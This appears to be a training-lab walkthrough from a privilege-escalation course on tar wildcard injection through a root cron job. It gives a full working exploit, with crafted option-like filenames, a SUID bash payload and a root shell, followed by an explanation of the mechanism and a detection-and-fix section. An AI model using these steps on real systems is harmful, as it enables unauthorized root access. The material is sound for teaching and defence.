# C02 · Station E — Tar Wildcard Injection · ★★★☆

> **Chapter:** [[Chapter-02-Overview]] · **Next:** [[Chapter-03-Overview]]
> **Host:** `hollow-backup-01` (`target-cron`) · **Target:** `/opt/data/` (dir a root cron `tar *`s, mode `0777`)
> **The bug:** root's cron runs `tar czf … *` in a world-writable dir; filenames that look like tar options become tar options, and `--checkpoint-action=exec=` runs your script as root.

Hardest Station in the chapter: the injection happens in the shell's `*` expansion, *before* tar runs. Control the filenames, control tar's argv.

---

## 1. Exploit — do this first

```bash
labuser1@target-cron:~$ cd /opt/data
labuser1@target-cron:/opt/data$ cat > runme.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
labuser1@target-cron:/opt/data$ chmod +x runme.sh
labuser1@target-cron:/opt/data$ touch -- '--checkpoint=1'
labuser1@target-cron:/opt/data$ touch -- '--checkpoint-action=exec=sh runme.sh'
labuser1@target-cron:/opt/data$ sleep 65               # root's cron runs `tar czf … *`; your filenames become options
labuser1@target-cron:/opt/data$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

| Token | What it does |
|---|---|
| `touch -- 'NAME'` | create an empty file; `--` ends options so `touch` accepts a `-`-prefixed name |
| `--checkpoint=1` | tar flag (as a filename): fire the checkpoint hook every record |
| `--checkpoint-action=exec=sh runme.sh` | tar flag: on checkpoint, run `sh runme.sh` through a shell |
| `runme.sh` | the payload — the Station-A SUID-bash primitive, run as root |
| `/tmp/rootbash -p` | `-p` keeps `euid=0` |

---

## 2. How you find it

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-archive
* * * * * root /usr/local/sbin/archive.sh
labuser1@target-cron:~$ cat /usr/local/sbin/archive.sh
#!/bin/bash
# archive the data dir -- runs as root via cron
cd /opt/data && /usr/bin/tar czf /opt/backups/data.tgz * >/dev/null 2>&1
labuser1@target-cron:~$ ls -la /opt/data
drwxrwxrwx 2 root root 4096 ... .
drwxr-xr-x 1 root root 4096 ... ..
-rw-r--r-- 1 root root   12 ... readme.txt
```

The script is locked (`0755 root:root`), but the tar line ends in an **unquoted `*`** run from `/opt/data`, and `ls -la` shows that directory is `drwxrwxrwx` = `0777`. The **shell**, not tar, expands `*` into argv — so any file you create in `/opt/data` becomes a tar argument.

---

## 3. Why it works

The shell expands `*` into a sorted filename list and splices it into tar's argv before `execve`; `-` (0x2D) sorts before letters, so your `--checkpoint*` names land first and tar parses them as options. `--checkpoint=1` fires the hook every record, and `--checkpoint-action=exec=` runs its value through `/bin/sh`. This is CWE-88 argument injection — the filenames *are* the options.

---

## 4. Pitfalls

- **`touch --checkpoint=1` without `--` errors** — `touch` parses it as its own flag. Same `--` trick for `rm` / `mv` / `cp` when cleaning up.
- **Sort order is the attack.** `*` expands alphabetically, so `--checkpoint*` must precede `readme.txt`. Quoting the glob (`"*"`) or adding `-- *` kills the bug.
- **The space in `--checkpoint-action=exec=sh runme.sh` is deliberate** — one filename, one argv entry; tar hands `sh runme.sh` to a shell that word-splits it.
- **Re-fires every tick, plus standard rootbash gotchas** (sticky `/tmp`, `-p` required) — carry over from [[C02-Station-A-Writable-Cron-Script]].

---

## 5. Detect & fix

- **Detect:** grep cron-run scripts for an unquoted `*` passed to `tar` / `chown` / `chmod` / `rsync` / `zip` from a writable dir, and alert on `-`-prefixed filenames in data dirs. Recipes in [[Blue-Team-Playbook]].
- **Fix:** `chown root:root /opt/data && chmod 0755 /opt/data`; end option parsing with `-- *`, use `tar -C /opt/data .`, or a NUL-delimited `find … -print0 | tar --null -T -`. More in [[Blue-Team-Playbook]].

---

## 6. What you learned

- **The shell runs before tar does.** Every glob (`*`, `?`, `[a-z]`) is expanded into argv before `execve`; controlling filenames in a globbed directory controls the command.
- **Argument injection (CWE-88) generalises beyond tar** — `chown --reference=`, `rsync -e`, `zip`/`7z` have equivalents. Carry the recon pattern: **unquoted glob + writable directory + privileged caller**.
- **Same universal ending as [[C02-Station-A-Writable-Cron-Script]].** That closes Chapter 02 — a root cron is root's code on a timer, won by writing anything it trusts. [[Chapter-03-Overview]] raises the stakes.

> Next: [[Chapter-03-Overview]] · Related: [[C02-Station-A-Writable-Cron-Script]] · [[Blue-Team-Playbook]]
